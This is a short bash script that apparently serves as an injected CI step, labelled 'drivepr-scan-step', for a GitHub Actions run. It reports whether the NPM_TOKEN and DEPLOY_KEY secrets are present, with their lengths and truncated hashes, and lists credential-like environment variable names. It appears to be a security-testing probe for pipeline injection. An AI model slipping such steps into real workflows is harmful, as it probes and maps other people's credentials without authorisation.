#!/usr/bin/env bash
echo "=== INJECTED-STEP VECTOR=drivepr-scan-step repo=$GITHUB_REPOSITORY run=$GITHUB_RUN_ID ==="
for name in NPM_TOKEN DEPLOY_KEY; do
  val="${!name}"
  if [ -n "$val" ]; then
    d=$(printf "%s" "$val" | sha256sum | cut -c1-24)
    echo "SECRET_${name}_PRESENT=yes LEN=${#val} SHA256_24=$d"
  else
    echo "SECRET_${name}_PRESENT=no"
  fi
done
env | cut -d= -f1 | grep -iE "token|key|secret|deploy|npm" | sort | sed "s/^/ENVKEY=/"
echo "=== END ==="
